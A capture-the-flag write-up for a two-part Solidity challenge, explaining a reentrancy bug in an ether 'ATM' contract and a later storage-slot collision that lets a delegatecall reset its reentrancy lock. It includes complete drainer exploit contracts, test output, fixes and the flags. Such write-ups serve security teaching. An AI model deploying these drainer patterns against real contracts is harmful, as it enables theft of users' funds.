# PP Farming

**SekaiCTF 2026** | Blockchain | Easy (Part 1) / Medium (Part 2)

A "Performance Point ATM" contract lets you deposit ether and withdraw it back — but it pays
you out *before* it updates your balance. That ordering mistake is a **reentrancy** bug: a
contract can call back into the ATM mid-payout and get paid again before it's ever marked as
paid. Sekai shipped this as a two-part series — a sequel handout, encrypted with the first
challenge's flag as the password, brought back the same bug wearing a disguise. We solved
both.

## Part 1 — PP Farming

### Target

`PerformancePointATM.sol`, deployed seeded with 10 ether. The win condition is simply:

```solidity
function isSolved() view public returns (bool) {
    return address(this).balance == 0;
}
```

Drain the contract to zero and you've solved it.

### The bug

```solidity
function withdrawPP() public {
    uint256 score = scores[msg.sender];
    require(score > 0, "Nothing to withdraw");
    (bool result, ) = msg.sender.call{value: score}("");  // (1) external call FIRST
    require(result, "Transfer failed");
    scores[msg.sender] = 0;                                 // (2) state zeroed AFTER
}
```

Solidity has a well-known rule of thumb called **checks-effects-interactions**: check your
requirements, update your own state, *then* talk to the outside world — in that order. This
function breaks the rule. It sends the caller's `score` in ether via a raw
`.call{value: score}("")` *before* zeroing `scores[msg.sender]`.

Here's why that matters: if the caller is a contract, that `.call` triggers the caller's
`receive()` function before `withdrawPP()` finishes running. At that exact moment,
`scores[msg.sender]` still holds its original, non-zero value — the ATM hasn't gotten around
to clearing it yet. So if the caller's `receive()` immediately calls `withdrawPP()` again, the
ATM sees the same non-zero balance and pays out a second time. And a third. This is
**reentrancy**: recursing back into a function before its bookkeeping has caught up, and
milking the gap.

### Exploit

`Exploit.sol` implements the recursive drain:

```solidity
contract Exploit {
    PerformancePointATM public immutable atm;

    constructor(address payable _atm) payable {
        atm = PerformancePointATM(_atm);
    }

    function attack() external payable {
        atm.donatePP{value: msg.value}(address(this));
        atm.withdrawPP();
    }

    receive() external payable {
        if (address(atm).balance > 0) {
            atm.withdrawPP();
        }
    }
}
```

1. `donatePP{value: d}(self)` — deposit `d` ether so `scores[exploit] == d`.
2. `withdrawPP()` — the ATM sends `d` ether to `exploit.receive()`.
3. `receive()` re-enters `withdrawPP()` while `scores[exploit]` is still `d` (never zeroed yet).
4. Repeat. The `receive()` guard `if (address(atm).balance > 0)` makes the recursion
   self-terminating — it stops the moment the ATM hits zero.

We picked the deposit `d` equal to the ATM's existing balance (10 ether), so the total in play
is 20 ether and the drain lands exactly on 0 after two sends. Any deposit that evenly divides
the seed works the same way.

```bash
cd poc
forge test -vv
```

```
[PASS] test_drain() (gas: 252628)
Logs:
  attacker balance (wei): 20000000000000000000   # 20 ether
```

**Fix:** zero `scores[msg.sender]` *before* making the external call (effects before
interactions), or guard `withdrawPP()` with a standard reentrancy lock.

### Flag

```
SEKAI{3Z_re3ntr4ncy_atTack5}
```

## Part 2 — PP Farming 2

The sequel's description read *"I fixed the issue. I think..."* — and the handout zip was
**AES-encrypted**, with a nice touch: the password is the Part 1 flag. It's a small reward for
having actually solved the first half, and a clue that the two challenges are linked:

```bash
7z x -p'SEKAI{3Z_re3ntr4ncy_atTack5}' blockchain_pp-farming-2.zip
```

### The "fix"

The v2 ATM adds a textbook reentrancy lock, and it also splits the withdrawal logic out into
a second contract, `PerformancePointHelper`, called via `delegatecall`:

```solidity
modifier noReentrancy() {
    require(!locked, "Reentrancy detected");
    locked = true;
    _;
    locked = false;
}

function withdrawPP() public noReentrancy {
    uint256 score = scores[msg.sender];
    require(score > 0, "Nothing to withdraw");
    (bool success, ) = performancePointHelper.delegatecall(
        abi.encodeWithSignature("processWithdrawal(address,uint256)", msg.sender, score)
    );
    require(success, "Transfer failed");
    scores[msg.sender] = 0;
}
```

A quick refresher on `delegatecall`: it runs the *helper's* code, but using the *ATM's*
storage. That's how proxy patterns work in Solidity — the logic lives in one contract, the
data lives in another. It also means the two contracts' storage layouts have to line up
perfectly, or variables start writing over each other.

They don't line up here. `locked` is now guarding the value-send, exactly like the fix for
Part 1's bug would suggest. So the direct Part-1-style reentry gets blocked by `require(!locked)`.
Something else has to give the lock a false sense of security.

### The bug: a storage-slot collision

Solidity contracts store their state variables in numbered slots (slot 0, slot 1, slot 2, ...),
in the order they're declared. A `delegatecall` doesn't know or care what the *names* of the
callee's variables are — it only knows slot numbers. If the helper and the ATM declare their
variables in a different order, a write the helper thinks is harmless can land on a completely
different variable in the ATM. That's a **storage-slot collision**.

Here, the two contracts' layouts collide exactly where it hurts:

| slot | Helper's variable | What that slot actually is in the ATM |
|------|--------------------|----------------------------------------|
| 0    | `id_number`        | `scores` (the balance mapping)          |
| 1    | `atm`               | `performancePointHelper`                |
| 2    | `helping` (bool)    | **`locked` (the reentrancy guard!)**    |

And the ATM's `fallback()` will `delegatecall` *any* selector it doesn't recognize into the
helper — with no `noReentrancy` guard on that path:

```solidity
fallback() external payable {
    bytes4 selector = msg.sig;
    bytes4 initSelector = bytes4(keccak256("processWithdrawal(address,uint256)"));
    require(selector != initSelector, "processWithdrawal blocked");
    // ...delegatecall into performancePointHelper...
}
```

The helper happens to expose `stopHelping()`, which just sets its own `helping = false`. But
run through the ATM's `fallback()`, that write lands on the ATM's slot 2 — which is `locked`.
So calling `atm.stopHelping()` mid-withdrawal **resets the reentrancy lock from the outside**,
and the original Part 1 bug (value sent before `scores` is zeroed) is wide open again.

### Exploit

`part2/Exploit.sol`:

```solidity
contract Exploit {
    PerformancePointATM public immutable atm;

    constructor(address payable _atm) payable {
        atm = PerformancePointATM(_atm);
    }

    function attack() external payable {
        atm.donatePP{value: msg.value}(address(this));
        atm.withdrawPP();
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok, "refund failed");
    }

    function _clearLock() internal {
        // hits ATM fallback() -> delegatecall helper.stopHelping() -> ATM.locked = false
        (bool ok, ) = address(atm).call(abi.encodeWithSignature("stopHelping()"));
        require(ok, "clearLock failed");
    }

    receive() external payable {
        if (address(atm).balance > 0) {
            _clearLock();          // reset the noReentrancy lock via the slot collision
            atm.withdrawPP();      // re-enter; scores[this] still nonzero
        }
    }
}
```

1. `donatePP{value: d}(self)` with `d = 10 ether` (the ATM's seed) so `scores[exploit] = d`.
2. `withdrawPP()` sets `locked = true`, then delegatecalls the helper, which sends `d` ether to
   `exploit.receive()` — before `scores[exploit]` is zeroed.
3. Inside `receive()`, call `atm.stopHelping()` first. That's an unrecognized selector, so it
   falls into `fallback()`, delegatecalls the helper, and flips the ATM's `locked` back to
   `false` — the slot collision in action.
4. Now call `withdrawPP()` again. The lock check passes, and `scores[exploit]` is still `d`
   (never zeroed), so it pays out again.
5. Self-terminating, same as Part 1: once `address(atm).balance` hits 0, `receive()` stops
   re-entering. With `d` equal to the seed, that's exactly two payouts.

```bash
cd part2 && forge test -vvv
```

```
[PASS] test_lockCollision()   -- startHelping()/stopHelping() via fallback flip ATM.locked
[PASS] test_drain()           -- atm.balance == 0 && isSolved() == true
```

**Fix:** effects-before-interactions still applies, and on top of that — never let an
unguarded `fallback()` delegatecall into code whose storage layout hasn't been deliberately
matched to the caller's. A proxy and its implementation must agree, slot for slot, on what
each variable means; here the helper's `helping` silently aliased the ATM's `locked`.

### Flag

```
SEKAI{pr0xie5_4r3_h4rD_2_3t4k3}
```

## Files

- [`Exploit.sol`](Exploit.sol) / [`PerformancePointATM.sol`](PerformancePointATM.sol) — Part 1
  target and drainer.
- [`part2/Exploit.sol`](part2/Exploit.sol) / [`part2/PerformancePointATM.sol`](part2/PerformancePointATM.sol)
  — Part 2 target (ATM + helper) and drainer.
